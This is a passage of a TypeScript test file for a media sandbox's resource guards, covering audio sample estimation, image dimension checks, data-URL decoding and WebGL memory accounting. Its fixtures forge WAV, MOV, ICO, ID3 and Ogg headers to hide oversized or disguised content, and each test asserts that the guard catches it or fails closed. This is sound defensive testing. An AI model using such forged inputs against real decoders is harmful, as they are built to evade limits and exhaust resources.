      dv.setUint16(22, 1, true); // mono
      dv.setUint32(24, 8000, true); // 8 kHz -> 6x resample to 48 kHz
      dv.setUint32(28, 8000, true);
      dv.setUint16(32, 1, true);
      dv.setUint16(34, 8, true);
      wav.set([0x64, 0x61, 0x74, 0x61], 36);
      dv.setUint32(40, dataSize, true);
      wav.fill(0x80, 44);
      return wav;
    };
    const stream0 = makeStreamingWav(0, 400_000);
    const est0 = estimateEncodedAudioSamples(stream0, 32_000_000, 48_000);
    assert.equal(est0.ok, true);
    assert.equal(est0.samples, 2_400_000, "streaming WAV data.size=0 must count remaining bytes to EOF");
    assert.equal(estimateEncodedAudioSamples(stream0, 1_000_000, 48_000).ok, false);

    const streamFF = makeStreamingWav(0xffffffff, 400_000);
    const estFF = estimateEncodedAudioSamples(streamFF, 32_000_000, 48_000);
    assert.equal(estFF.ok, true);
    assert.equal(estFF.samples, 2_400_000, "non-RF64 WAV data.size=0xffffffff must count remaining bytes to EOF");
  }

  // 1b. WAVE_FORMAT_EXTENSIBLE (0xfffe) must resolve SubFormat GUID: valid PCM passes, MP3 (0x0055) parses
  // actual MPEG frames regardless of forged fmt.sr/bps, and unknown SubFormat / truncated fmt fail closed.
  {
    // MPEG-2.5 Layer 3, 8 kbps (brIdx=1), 8000 Hz (srIdx=2), stereo (chMode=0), pad=0 -> frameSize = 72 bytes, 576*2*6 = 6912 samples/frame @ 48kHz.
    const mp3Frame = new Uint8Array(72);
    mp3Frame.set([0xff, 0xe3, 0x18, 0x00], 0);
    const mp3Payload = concatU8(...Array.from({ length: 100 }, () => mp3Frame)); // 100 frames = 691,200 resampled samples!

    const makeExtWav = (subFormatTag: number, sr: number, bps: number, payload: Uint8Array, badGuid = false): Uint8Array => {
      const fmtSize = 40;
      const wav = new Uint8Array(12 + 8 + fmtSize + 8 + payload.length);
      const dv = new DataView(wav.buffer);
      wav.set([0x52, 0x49, 0x46, 0x46], 0);
      dv.setUint32(4, wav.length - 8, true);
      wav.set([0x57, 0x41, 0x56, 0x45, 0x66, 0x6d, 0x74, 0x20], 8);
      dv.setUint32(16, fmtSize, true);
      dv.setUint16(20, 0xfffe, true); // WAVE_FORMAT_EXTENSIBLE
      dv.setUint16(22, 1, true);
      dv.setUint32(24, sr, true);
      dv.setUint32(28, 2000, true);
      dv.setUint16(32, Math.max(1, bps / 8), true);
      dv.setUint16(34, bps, true);
      dv.setUint16(36, 22, true);
      dv.setUint16(38, bps, true);
      dv.setUint32(40, 4, true);
      dv.setUint32(44, subFormatTag, true);
      dv.setUint16(48, 0x0000, true);
      dv.setUint16(50, badGuid ? 0x0099 : 0x0010, true);
      wav.set([0x80, 0x00, 0x00, 0xaa, 0x00, 0x38, 0x9b, 0x71], 52);
      wav.set([0x64, 0x61, 0x74, 0x61], 60);
      dv.setUint32(64, payload.length, true);
      wav.set(payload, 68);
      return wav;
    };

    const validExtPcm = makeExtWav(0x0001, 48000, 16, new Uint8Array(2000));
    const pcmEst = estimateEncodedAudioSamples(validExtPcm, 32_000_000, 48_000);
    assert.equal(pcmEst.ok, true);
    assert.equal(pcmEst.samples, 1000, "valid WAVE_FORMAT_EXTENSIBLE PCM must estimate accurately");

    // Forged fmt.sr=48000, bps=64 hiding 8kHz stereo MP3 (SubFormat=0x0055): must compute real 691,200 MP3 samples, not 900!
    const forgedExtMp3 = makeExtWav(0x0055, 48000, 64, mp3Payload);
    const extMp3Est = estimateEncodedAudioSamples(forgedExtMp3, 32_000_000, 48_000);
    assert.equal(extMp3Est.ok, true);
    assert.equal(extMp3Est.samples, 691_200, "WAVE_FORMAT_EXTENSIBLE MP3 must parse actual MPEG frames");
    assert.equal(estimateEncodedAudioSamples(forgedExtMp3, 500_000, 48_000).ok, false);

    // Plain 0x0055 MP3-in-WAV with forged fmt.sr=48000 must also parse actual MPEG frames.
    const plainMp3Wav = new Uint8Array(44 + mp3Payload.length);
    const pdv = new DataView(plainMp3Wav.buffer);
    plainMp3Wav.set([0x52, 0x49, 0x46, 0x46], 0);
    pdv.setUint32(4, plainMp3Wav.length - 8, true);
    plainMp3Wav.set([0x57, 0x41, 0x56, 0x45, 0x66, 0x6d, 0x74, 0x20], 8);
    pdv.setUint32(16, 16, true);
    pdv.setUint16(20, 0x0055, true);
    pdv.setUint16(22, 1, true);
    pdv.setUint32(24, 48000, true);
    pdv.setUint32(28, 2000, true);
    pdv.setUint16(32, 1, true);
    pdv.setUint16(34, 0, true);
    plainMp3Wav.set([0x64, 0x61, 0x74, 0x61], 36);
    pdv.setUint32(40, mp3Payload.length, true);
    plainMp3Wav.set(mp3Payload, 44);
    const plainMp3Est = estimateEncodedAudioSamples(plainMp3Wav, 32_000_000, 48_000);
    assert.equal(plainMp3Est.ok, true);
    assert.equal(plainMp3Est.samples, 691_200);

    // Unknown SubFormat GUID / unsupported compressed WAV codec must fail closed.
    assert.equal(estimateEncodedAudioSamples(makeExtWav(0x0001, 48000, 16, new Uint8Array(100), true), 32_000_000, 48_000).ok, false);
    assert.equal(estimateEncodedAudioSamples(makeExtWav(0xf1ac, 48000, 16, new Uint8Array(100)), 32_000_000, 48_000).ok, false);
  }

  // 2. QuickTime MOV `wave > esds` inside stsd must be traversed so low codec sample rate (8 kHz) and PCE fail-closed apply.
  {
    const makeEsds = (aot: number, srIdx: number, chCfg: number): Uint8Array => {
      const b0 = ((aot & 0x1f) << 3) | ((srIdx >> 1) & 0x07);
      const b1 = ((srIdx & 0x01) << 7) | ((chCfg & 0x0f) << 3);
      const decSpec = new Uint8Array([0x05, 0x02, b0, b1]);
      const decCfg = concatU8(new Uint8Array([0x04, 13 + decSpec.length, 0x40, 0x15, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0]), decSpec);
      const esDescr = concatU8(new Uint8Array([0x03, 3 + decCfg.length, 0, 1, 0]), decCfg);
      return box("esds", concatU8(new Uint8Array(4), esDescr));
    };
    const makeWaveMov = (esdsBox: Uint8Array, stszCount = 200): Uint8Array => {
      const ftyp = box("ftyp", new Uint8Array([0x71, 0x74, 0x20, 0x20, 0, 0, 0, 0]));
      const mvhdBody = new Uint8Array(20);
      new DataView(mvhdBody.buffer).setUint32(12, 48000, false);
      new DataView(mvhdBody.buffer).setUint32(16, 48000, false);
      const mdhdBody = new Uint8Array(20);
      new DataView(mdhdBody.buffer).setUint32(12, 48000, false);
      new DataView(mdhdBody.buffer).setUint32(16, 48000, false);
      const hdlrBody = new Uint8Array(12);
      hdlrBody.set([0x73, 0x6f, 0x75, 0x6e], 8);
      const waveBox = box("wave", concatU8(box("frma", new Uint8Array([0x6d, 0x70, 0x34, 0x61])), esdsBox));
      const entryHdr = new Uint8Array(36);
      const edv = new DataView(entryHdr.buffer);
      edv.setUint32(0, 36 + waveBox.length, false);
      entryHdr.set([0x6d, 0x70, 0x34, 0x61], 4); // mp4a
      edv.setUint16(24, 1, false); // forged channels = 1
      edv.setUint16(32, 48000, false); // forged sr = 48000 (while wave>esds is 8000 Hz!)
      const stsd = box("stsd", concatU8(new Uint8Array([0, 0, 0, 0, 0, 0, 0, 1]), entryHdr, waveBox));
      const sttsBody = new Uint8Array(16);
      new DataView(sttsBody.buffer).setUint32(4, 1, false);
      new DataView(sttsBody.buffer).setUint32(8, stszCount, false);
      new DataView(sttsBody.buffer).setUint32(12, 1024, false);
      const stszBody = new Uint8Array(12);
      new DataView(stszBody.buffer).setUint32(4, 32, false);
      new DataView(stszBody.buffer).setUint32(8, stszCount, false);
      const stbl = box("stbl", concatU8(stsd, box("stts", sttsBody), box("stsz", stszBody)));
      return concatU8(ftyp, box("moov", concatU8(box("mvhd", mvhdBody), box("trak", box("mdia", concatU8(box("mdhd", mdhdBody), box("hdlr", hdlrBody), box("minf", stbl)))))));
    };
    // AAC-LC 8 kHz (srIdx=11) 5.1 (chCfg=6) inside wave>esds: 200 * 2048 (SBR guard for <=24kHz) * 6ch * 6x resample = 14,745,600 samples!
    const mov8k = makeWaveMov(makeEsds(2, 11, 6), 200);
    const est8k = estimateEncodedAudioSamples(mov8k, 32_000_000, 48_000);
    assert.equal(est8k.ok, true);
    assert.ok(est8k.samples >= 14_000_000, `wave>esds 8kHz 5.1 must include 6x resample, got ${est8k.samples}`);
    assert.equal(estimateEncodedAudioSamples(mov8k, 5_000_000, 48_000).ok, false);

    // PCE (chCfg=0) hidden inside QuickTime wave>esds must fail closed.
    const movPce = makeWaveMov(makeEsds(2, 3, 0), 10);
    assert.equal(estimateEncodedAudioSamples(movPce, 32_000_000, 48_000).ok, false, "wave>esds PCE must fail closed");
  }

  // 3. inspectEncodedImageDimensions parses PNG, GIF, JPEG, WebP (VP8/VP8L/VP8X), BMP, ICO (incl. embedded PNG),
  // and AVIF (`ispe`), and fails closed on SVG and unrecognized/truncated binaries.
  {
    assert.equal(MAX_IMAGE_BLOB_BYTES, 50 * 1024 * 1024);

    // PNG 16384x16384
    const png = new Uint8Array(33);
    png.set([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 13, 0x49, 0x48, 0x44, 0x52], 0);
    new DataView(png.buffer).setUint32(16, 16384, false);
    new DataView(png.buffer).setUint32(20, 16384, false);
    assert.deepEqual(inspectEncodedImageDimensions(png), { ok: true, width: 16384, height: 16384, format: "png" });

    // GIF89a with small 16x16 logical screen but oversized 8192x8192 sub-frame descriptor
    const gif = new Uint8Array(24);
    gif.set([0x47, 0x49, 0x46, 0x38, 0x39, 0x61], 0);
    const gdv = new DataView(gif.buffer);
    gdv.setUint16(6, 16, true);
    gdv.setUint16(8, 16, true);
    gif[13] = 0x2c;
    gdv.setUint16(18, 8192, true);
    gdv.setUint16(20, 8192, true);
    assert.deepEqual(inspectEncodedImageDimensions(gif), { ok: true, width: 8192, height: 8192, format: "gif", aspectUncertain: true });

    // JPEG SOF0 12000x9000
    const jpg = new Uint8Array([0xff, 0xd8, 0xff, 0xc0, 0x00, 0x0b, 0x08, 0x23, 0x28, 0x2e, 0xe0, 0x01, 0x00, 0x00, 0x00, 0xff, 0xd9]);
    assert.deepEqual(inspectEncodedImageDimensions(jpg), { ok: true, width: 12000, height: 9000, format: "jpeg" });

    // WebP VP8X 10000x8000
    const webp = new Uint8Array(30);
    webp.set([0x52, 0x49, 0x46, 0x46], 0);
    new DataView(webp.buffer).setUint32(4, 22, true);
    webp.set([0x57, 0x45, 0x42, 0x50, 0x56, 0x50, 0x38, 0x58], 8);
    new DataView(webp.buffer).setUint32(16, 10, true);
    const w1 = 10000 - 1;
    const h1 = 8000 - 1;
    webp[24] = w1 & 0xff;
    webp[25] = (w1 >> 8) & 0xff;
    webp[26] = (w1 >> 16) & 0xff;
    webp[27] = h1 & 0xff;
    webp[28] = (h1 >> 8) & 0xff;
    webp[29] = (h1 >> 16) & 0xff;
    assert.deepEqual(inspectEncodedImageDimensions(webp), { ok: true, width: 10000, height: 8000, format: "webp" });

    // BMP BITMAPINFOHEADER 6000x-7000 (top-down negative height)
    const bmp = new Uint8Array(54);
    bmp.set([0x42, 0x4d], 0);
    const bdv = new DataView(bmp.buffer);
    bdv.setUint32(14, 40, true);
    bdv.setInt32(18, 6000, true);
    bdv.setInt32(22, -7000, true);
    assert.deepEqual(inspectEncodedImageDimensions(bmp), { ok: true, width: 6000, height: 7000, format: "bmp" });

    // ICO claiming 16x16 in directory but embedding a 16384x16384 PNG payload (including forged imgSize = 0)
    const ico = new Uint8Array(6 + 16 + png.length);
    const idv = new DataView(ico.buffer);
    idv.setUint16(2, 1, true);
    idv.setUint16(4, 1, true);
    ico[6] = 16;
    ico[7] = 16;
    idv.setUint32(6 + 8, png.length, true);
    idv.setUint32(6 + 12, 22, true);
    ico.set(png, 22);
    assert.deepEqual(inspectEncodedImageDimensions(ico), { ok: true, width: 16384, height: 16384, format: "ico", aspectUncertain: true });
    idv.setUint32(6 + 8, 0, true);
    assert.deepEqual(inspectEncodedImageDimensions(ico), { ok: true, width: 16384, height: 16384, format: "ico", aspectUncertain: true });

    // Duplicate WAV fmt chunk must fail closed so a trailing fake PCM fmt cannot shadow an earlier MP3/8kHz fmt.
    const dupFmtWav = new Uint8Array(44 + 24);
    const ddv = new DataView(dupFmtWav.buffer);
    dupFmtWav.set([0x52, 0x49, 0x46, 0x46], 0);
    ddv.setUint32(4, dupFmtWav.length - 8, true);
    dupFmtWav.set([0x57, 0x41, 0x56, 0x45, 0x66, 0x6d, 0x74, 0x20], 8);
    ddv.setUint32(16, 16, true);
    ddv.setUint16(20, 1, true);
    ddv.setUint16(22, 1, true);
    ddv.setUint32(24, 8000, true);
    ddv.setUint32(28, 8000, true);
    ddv.setUint16(32, 1, true);
    ddv.setUint16(34, 8, true);
    dupFmtWav.set([0x64, 0x61, 0x74, 0x61], 36);
    ddv.setUint32(40, 0, true);
    // Re-run with finite data=0 + second fmt chunk (make data=2 bytes so parser reaches second fmt).
    const dupFmtWav2 = new Uint8Array(46 + 24);
    dupFmtWav2.set(dupFmtWav.subarray(0, 44), 0);
    const ddv2 = new DataView(dupFmtWav2.buffer);
    ddv2.setUint32(4, dupFmtWav2.length - 8, true);
    ddv2.setUint32(40, 2, true);
    dupFmtWav2.set(dupFmtWav.subarray(12, 36), 46);
    assert.equal(estimateEncodedAudioSamples(dupFmtWav2, 32_000_000, 48_000).ok, false, "duplicate WAV fmt chunk must fail closed");

    // AVIF with meta > iprp > ipco > ispe (16384x16384)
    const ispeBody = new Uint8Array(12);
    new DataView(ispeBody.buffer).setUint32(4, 16384, false);
    new DataView(ispeBody.buffer).setUint32(8, 16384, false);
    const avif = concatU8(
      box("ftyp", new Uint8Array([0x61, 0x76, 0x69, 0x66, 0, 0, 0, 0])),
      box("meta", concatU8(new Uint8Array(4), box("iprp", box("ipco", box("ispe", ispeBody))))),
    );
    assert.deepEqual(inspectEncodedImageDimensions(avif), { ok: true, width: 16384, height: 16384, format: "avif" });

    // SVG and unknown binary fail closed
    const svgRes = inspectEncodedImageDimensions(new TextEncoder().encode('<svg xmlns="http://www.w3.org/2000/svg" width="16" height="16"/>'));
    assert.equal(svgRes.ok, false);
    if (!svgRes.ok) assert.equal(svgRes.isSvg, true);
    assert.equal(inspectEncodedImageDimensions(new Uint8Array([0x01, 0x02, 0x03, 0x04, 0x05])).ok, false);

    // 4. decodeDataUrlBytes preserves raw percent-encoded octets (valid & invalid UTF-8) and rejects malformed/oversized inputs.
    const utf8Pct = decodeDataUrlBytes("data:application/octet-stream,%C3%A9", 1024);
    assert.equal(utf8Pct.ok, true);
    if (utf8Pct.ok) assert.deepEqual(Array.from(utf8Pct.bytes), [0xc3, 0xa9]);
    const pngMagicPct = decodeDataUrlBytes("data:image/png,%89%50%4E%47", 1024);
    assert.equal(pngMagicPct.ok, true);
    if (pngMagicPct.ok) assert.deepEqual(Array.from(pngMagicPct.bytes), [0x89, 0x50, 0x4e, 0x47]);
    assert.equal(decodeDataUrlBytes("data:image/png,%ZZ", 1024).ok, false);
    assert.equal(decodeDataUrlBytes("data:image/png,%8", 1024).ok, false);
    // Raw non-ASCII Unicode code points in non-base64 data: URLs are UTF-8-encoded per WHATWG URL/Fetch.
    const snowman = decodeDataUrlBytes("data:image/png,\u2603", 1024);
    assert.equal(snowman.ok, true);
    if (snowman.ok) assert.deepEqual(Array.from(snowman.bytes), [0xe2, 0x98, 0x83]);
    assert.equal(decodeDataUrlBytes("data:image/png,\u2603\u2603", 5).ok, false);
    assert.equal(decodeDataUrlBytes("data:image/png,12345", 4).ok, false);

    // 5. Unowned WebGL containers/resources (when create* descriptor is non-configurable) release cleanly on delete,
    // while known foreign-context objects remain protected from cross-context deletion.
    const origWebGL = (globalThis as Record<string, unknown>).WebGLRenderingContext;
    try {
      class MockWebGL {
        boundTex: object | null = null;
        boundFb: object | null = null;
        attachedTex: object | null = null;
        getParameter(p: number) {
          if (p === 0x8069 /* TEXTURE_BINDING_2D */) return this.boundTex;
          if (p === 0x8ca6 /* FRAMEBUFFER_BINDING */) return this.boundFb;
          return null;
        }
        getFramebufferAttachmentParameter(_t: number, _a: number, pname: number) {
          if (pname === 0x8cd0) return this.attachedTex ? 0x1702 : 0;
          if (pname === 0x8cd1) return this.attachedTex;
          return 0;
        }
        texImage2D() {}
        framebufferTexture2D(_t: number, _a: number, _tt: number, tex: object | null, _level: number) {
          this.attachedTex = tex;
        }
        deleteTexture() {}
        deleteFramebuffer() {}
      }
      // Make createFramebuffer non-configurable so its creator wrapper cannot be installed.
      Object.defineProperty(MockWebGL.prototype, "createFramebuffer", {
        configurable: false,
        writable: false,
        value() {
          return { kind: "unowned-fb" };
        },
      });
      Object.defineProperty(MockWebGL.prototype, "createTexture", {
        configurable: true,
        writable: true,
        value() {
          return { kind: "owned-tex" };
        },
      });
      (globalThis as Record<string, unknown>).WebGLRenderingContext = MockWebGL;
      const { webgl } = installGraphicsAllocationGuards({ maxLiveWebglBytes: 128 * 1024 * 1024 });
      const ctx1 = new MockWebGL() as MockWebGL & { createFramebuffer(): object; createTexture(): object };
      const ctx2 = new MockWebGL() as MockWebGL & { createFramebuffer(): object; createTexture(): object };
      const tex1 = ctx1.createTexture();
      const fbUnowned = ctx1.createFramebuffer();
      ctx1.boundTex = tex1;
      (ctx1.texImage2D as (...a: unknown[]) => void)(0x0de1, 0, 0x1908, 1024, 1024, 0, 0x1908, 0x1401, null);
      assert.equal(webgl.liveBytes(), 1024 * 1024 * 4);
      ctx1.boundFb = fbUnowned;
      ctx1.framebufferTexture2D(0x8d40, 0x8ce0, 0x0de1, tex1, 0);
      ctx1.boundFb = null;
      (ctx2.deleteTexture as (t: object) => void)(tex1);
      assert.equal(webgl.liveBytes(), 1024 * 1024 * 4, "foreign context deleteTexture must not release VRAM");
      (ctx1.deleteTexture as (t: object) => void)(tex1);
      assert.equal(webgl.liveBytes(), 1024 * 1024 * 4, "unbound FBO must still retain deleted texture VRAM");
      // Also test a truly unowned FBO (never seen by createFramebuffer or getBound) that was recorded only in containerSlots?
      // Here fbUnowned was observed via getBound on ctx1 -> owned by ctx1, so ctx2.deleteFramebuffer(fbUnowned) is blocked
      // while ctx1.deleteFramebuffer(fbUnowned) releases!
      (ctx2.deleteFramebuffer as (f: object) => void)(fbUnowned);
      assert.equal(webgl.liveBytes(), 1024 * 1024 * 4, "foreign context deleteFramebuffer must not release retained VRAM");
      (ctx1.deleteFramebuffer as (f: object) => void)(fbUnowned);
      assert.equal(webgl.liveBytes(), 0, "owning context deleteFramebuffer must release retained VRAM");
      // Also verify deleteFramebuffer(null) is a safe no-op.
      (ctx1.deleteFramebuffer as (f: unknown) => void)(null);
    } finally {
      if (origWebGL === undefined) delete (globalThis as Record<string, unknown>).WebGLRenderingContext;
      else (globalThis as Record<string, unknown>).WebGLRenderingContext = origWebGL;
    }
  }
});

test("Pass 21: ID3v2 container re-dispatch, MP3 framing limits, AIFC/MP4 bounds, CSS/raster image guards, Path2D & WebGL array mip accounting, and sandbox HTML-injection lockdown", () => {
  const concatU8 = (...parts: Uint8Array[]): Uint8Array => {
    let total = 0;
    for (const p of parts) total += p.length;
    const out = new Uint8Array(total);
    let off = 0;
    for (const p of parts) {
      out.set(p, off);
      off += p.length;
    }
    return out;
  };
  const makeId3v2 = (payloadBytes = 0): Uint8Array => {
    const out = new Uint8Array(10 + payloadBytes);
    out.set([0x49, 0x44, 0x33, 0x03, 0x00, 0x00], 0);
    out[6] = (payloadBytes >> 21) & 0x7f;
    out[7] = (payloadBytes >> 14) & 0x7f;
    out[8] = (payloadBytes >> 7) & 0x7f;
    out[9] = payloadBytes & 0x7f;
    return out;
  };
  // Valid MPEG-1 Layer III 44.1 kHz stereo 128 kbps frame (417 bytes, 1152 samples/ch = 2304 samples)
  const makeMp3Frame = (): Uint8Array => {
    const f = new Uint8Array(417);
    f[0] = 0xff;
    f[1] = 0xfb;
    f[2] = 0x90;
    f[3] = 0x00;
    return f;
  };
  const makeFlacHeader = (sampleRate: number, channels: number, totalSamples: number): Uint8Array => {
    const out = new Uint8Array(4 + 4 + 34);
    out.set([0x66, 0x4c, 0x61, 0x43], 0); // fLaC
    out[4] = 0x80; // last metadata block, STREAMINFO (0)
    out[5] = 0;
    out[6] = 0;
    out[7] = 34;
    // STREAMINFO bytes 10..17: 20b sampleRate, 3b (ch-1), 5b (bps-1), 36b totalSamples
    const b10 = (sampleRate >> 12) & 0xff;
    const b11 = (sampleRate >> 4) & 0xff;
    const b12 = ((sampleRate & 0x0f) << 4) | (((channels - 1) & 0x07) << 1) | ((15 >> 4) & 0x01);
    const b13 = ((15 & 0x0f) << 4) | Math.floor(totalSamples / 0x100000000);
    out[8 + 10] = b10;
    out[8 + 11] = b11;
    out[8 + 12] = b12;
    out[8 + 13] = b13;
    new DataView(out.buffer).setUint32(8 + 14, totalSamples >>> 0, false);
    return out;
  };
  const makePcmWav = (sampleRate: number, channels: number, dataBytes: number): Uint8Array => {
    const out = new Uint8Array(44);
    const dv = new DataView(out.buffer);
    out.set([0x52, 0x49, 0x46, 0x46], 0);
    dv.setUint32(4, 36 + dataBytes, true);
    out.set([0x57, 0x41, 0x56, 0x45, 0x66, 0x6d, 0x74, 0x20], 8);
    dv.setUint32(16, 16, true);
    dv.setUint16(20, 1, true);
    dv.setUint16(22, channels, true);
    dv.setUint32(24, sampleRate, true);
    dv.setUint32(28, sampleRate * channels * 2, true);
    dv.setUint16(32, channels * 2, true);
    dv.setUint16(34, 16, true);
    out.set([0x64, 0x61, 0x74, 0x61], 36);
    dv.setUint32(40, dataBytes, true);
    return out;
  };
  const makeOggPage = (granule: number, payload: Uint8Array, flags = 0x02): Uint8Array => {
    const page = new Uint8Array(27 + 1 + payload.length);
    const dv = new DataView(page.buffer);
    page.set([0x4f, 0x67, 0x67, 0x53, 0x00, flags], 0);
    dv.setUint32(6, granule >>> 0, true);
    dv.setUint32(10, Math.floor(granule / 0x100000000) >>> 0, true);
    page[26] = 1;
    page[27] = payload.length;
    page.set(payload, 28);
    return page;
  };

  // 1. ID3v2-prefixed non-MPEG containers (FLAC, Ogg Opus, WAV) followed by a trailing MP3 frame
  // must re-dispatch to the inner container parser instead of undercounting via MP3 sync search.
  {
    const id3FlacBig = concatU8(makeId3v2(0), makeFlacHeader(48000, 8, 960_000), makeMp3Frame());
    const estFlacBig = estimateEncodedAudioSamples(id3FlacBig, 32_000_000, 48_000);
    assert.equal(estFlacBig.ok, true);
    assert.ok(estFlacBig.samples >= 7_680_000, `ID3v2+FLAC must estimate >=7.68M samples, got ${estFlacBig.samples}`);
    assert.equal(estimateEncodedAudioSamples(id3FlacBig, 5_000_000, 48_000).ok, false);

    const opusHead = new Uint8Array(19);
    opusHead.set([0x4f, 0x70, 0x75, 0x73, 0x48, 0x65, 0x61, 0x64], 0); // OpusHead
    opusHead[8] = 1;
    opusHead[9] = 2; // 2 channels
    const id3OpusClean = concatU8(
      makeId3v2(0),
      makeOggPage(0, opusHead, 0x02),
      makeOggPage(960_000, new Uint8Array([0x01]), 0x04),
    );
    const estOpus = estimateEncodedAudioSamples(id3OpusClean, 32_000_000, 48_000);
    assert.equal(estOpus.ok, true);
    assert.ok(estOpus.samples >= 1_920_000, `ID3v2+OggOpus must estimate >=1.92M samples, got ${estOpus.samples}`);
    assert.equal(estimateEncodedAudioSamples(id3OpusClean, 1_000_000, 48_000).ok, false);
    // Appending a trailing MP3 frame after ID3v2+OggOpus must fail closed (never undercount as 1 MP3 frame).
    const id3OpusSmuggled = concatU8(id3OpusClean, makeMp3Frame());
    assert.equal(estimateEncodedAudioSamples(id3OpusSmuggled, 32_000_000, 48_000).ok, false);

    const id3Wav = concatU8(makeId3v2(0), makePcmWav(48000, 2, 4_800_000), makeMp3Frame());
    const estWav = estimateEncodedAudioSamples(id3Wav, 32_000_000, 48_000);
    assert.equal(estWav.ok, true);
    assert.ok(estWav.samples >= 2_400_000, `ID3v2+WAV must estimate >=2.4M samples, got ${estWav.samples}`);
    assert.equal(estimateEncodedAudioSamples(id3Wav, 1_000_000, 48_000).ok, false);

    // ID3v2 followed by unrecognized container (EBML/WebM) + trailing MP3 frame must fail closed.
    const ebmlPrefix = new Uint8Array([0x1a, 0x45, 0xdf, 0xa3, 0x9f, 0x42, 0x86, 0x81, 0x01, 0x42, 0xf7, 0x81, 0x01]);
    const id3Ebml = concatU8(makeId3v2(0), ebmlPrefix, makeMp3Frame());
    assert.equal(estimateEncodedAudioSamples(id3Ebml, 32_000_000, 48_000).ok, false, "ID3v2+EBML must fail closed");

    // Malformed syncsafe MSB bit in ID3v2 header or > 64 stacked ID3v2 headers must fail closed.
    const badSyncsafe = makeId3v2(0);
    badSyncsafe[6] = 0x80;
    assert.equal(estimateEncodedAudioSamples(concatU8(badSyncsafe, makeMp3Frame()), 32_000_000, 48_000).ok, false);
    const stacked65 = concatU8(...Array.from({ length: 65 }, () => makeId3v2(0)), makeMp3Frame());
    assert.equal(estimateEncodedAudioSamples(stacked65, 32_000_000, 48_000).ok, false);

    // Valid ID3v2 + MP3 frames + trailing ID3v1 tag still estimates cleanly.
    const id3v1 = new Uint8Array(128);
    id3v1.set([0x54, 0x41, 0x47], 0); // TAG
    const validMp3 = concatU8(makeId3v2(16), makeMp3Frame(), makeMp3Frame(), id3v1);
    const estMp3 = estimateEncodedAudioSamples(validMp3, 32_000_000, 48_000);
    assert.equal(estMp3.ok, true);
    assert.ok(estMp3.samples >= 4608, `valid ID3v2+MP3 must pass, got ${estMp3.samples}`);

    // MP3 with >256-byte non-MPEG gap or embedded FLAC/Ogg container must fail closed.
    const gappedMp3 = concatU8(makeMp3Frame(), new Uint8Array(512), makeMp3Frame());
    assert.equal(estimateEncodedAudioSamples(gappedMp3, 32_000_000, 48_000).ok, false, "MP3 >256B gap must fail closed");
    const embeddedFlacMp3 = concatU8(makeMp3Frame(), makeFlacHeader(48000, 2, 1000), makeMp3Frame());
    assert.equal(estimateEncodedAudioSamples(embeddedFlacMp3, 32_000_000, 48_000).ok, false, "MP3 with embedded fLaC must fail closed");

    // Split-frame MPEG-in-WAV (WAV fmt tag 0x55 whose data begins 400 bytes partway through an MP3 frame) must still pass!
    const splitMp3Data = concatU8(new Uint8Array(400).fill(0x55), makeMp3Frame(), makeMp3Frame());
    const mp3WavHdr = new Uint8Array(44);
    const mdv = new DataView(mp3WavHdr.buffer);
    mp3WavHdr.set([0x52, 0x49, 0x46, 0x46], 0);
    mdv.setUint32(4, 36 + splitMp3Data.length, true);
    mp3WavHdr.set([0x57, 0x41, 0x56, 0x45, 0x66, 0x6d, 0x74, 0x20], 8);
    mdv.setUint32(16, 16, true);
    mdv.setUint16(20, 0x55, true); // MPEG Layer 3 in WAV
    mdv.setUint16(22, 2, true);
    mdv.setUint32(24, 44100, true);
    mdv.setUint32(28, 16000, true);
    mdv.setUint16(32, 1, true);
    mdv.setUint16(34, 0, true);
    mp3WavHdr.set([0x64, 0x61, 0x74, 0x61], 36);
    mdv.setUint32(40, splitMp3Data.length, true);
    const estSplitWav = estimateEncodedAudioSamples(concatU8(mp3WavHdr, splitMp3Data), 32_000_000, 48_000);
    assert.equal(estSplitWav.ok, true, "split-frame MPEG-in-WAV (>256B before first sync) must remain allowed");
    assert.ok(estSplitWav.samples >= 4608, `split-frame MPEG-in-WAV must count frames, got ${estSplitWav.samples}`);
  }

  // 2. AIFC compressed codecs fail closed; uncompressed AIFC passes; streaming AIFF SSND size=0 accounts to EOF.
  {
    const makeAifc = (compFourcc: string, frames: number, ssndSize: number, extraTail = 0): Uint8Array => {
      const commBody = new Uint8Array(22);
      const cdv = new DataView(commBody.buffer);
      cdv.setUint16(0, 2, false); // channels
      cdv.setUint32(2, frames, false); // numSampleFrames
      cdv.setUint16(6, 16, false); // sampleSize
      // 80-bit IEEE 754 extended for 44100 Hz: exp=0x400e, mant=0xac44000000000000
      cdv.setUint16(8, 0x400e, false);
      cdv.setUint32(10, 0xac440000, false);
      for (let i = 0; i < 4; i++) commBody[18 + i] = compFourcc.charCodeAt(i);
      const comm = concatU8(new Uint8Array([0x43, 0x4f, 0x4d, 0x4d, 0, 0, 0, 22]), commBody);
      const ssndHdr = new Uint8Array(16 + extraTail);
      ssndHdr.set([0x53, 0x53, 0x4e, 0x44], 0);
      new DataView(ssndHdr.buffer).setUint32(4, ssndSize, false);
      const body = concatU8(new Uint8Array([0x41, 0x49, 0x46, 0x43]), comm, ssndHdr);
      const form = new Uint8Array(8);
      form.set([0x46, 0x4f, 0x52, 0x4d], 0);
      new DataView(form.buffer).setUint32(4, body.length, false);
      return concatU8(form, body);
    };
    assert.equal(estimateEncodedAudioSamples(makeAifc("ima4", 1000, 100), 32_000_000, 48_000).ok, false, "AIFC ima4 must fail closed");
    assert.equal(estimateEncodedAudioSamples(makeAifc("MAC6", 1000, 100), 32_000_000, 48_000).ok, false, "AIFC MAC6 must fail closed");
    const okSowt = estimateEncodedAudioSamples(makeAifc("sowt", 1000, 4008), 32_000_000, 48_000);
    assert.equal(okSowt.ok, true, "AIFC sowt uncompressed PCM must pass");
    // Streaming SSND size === 0 with 40000 bytes trailing PCM (0 frames declared in COMM) must account trailing PCM bytes.
    const streamAifc = estimateEncodedAudioSamples(makeAifc("NONE", 0, 0, 40000), 32_000_000, 48_000);
    assert.equal(streamAifc.ok, true);
    assert.ok(streamAifc.samples >= 20000, `streaming AIFC SSND size=0 must account trailing bytes, got ${streamAifc.samples}`);
  }

  // 3. MP4 stz2 compact sample size table and stsd >16 entries fail-closed.
  {
    const box = (type: string, body: Uint8Array): Uint8Array => {
      const out = new Uint8Array(8 + body.length);
      new DataView(out.buffer).setUint32(0, out.length, false);
      for (let i = 0; i < 4; i++) out[4 + i] = type.charCodeAt(i);
      out.set(body, 8);
      return out;
    };
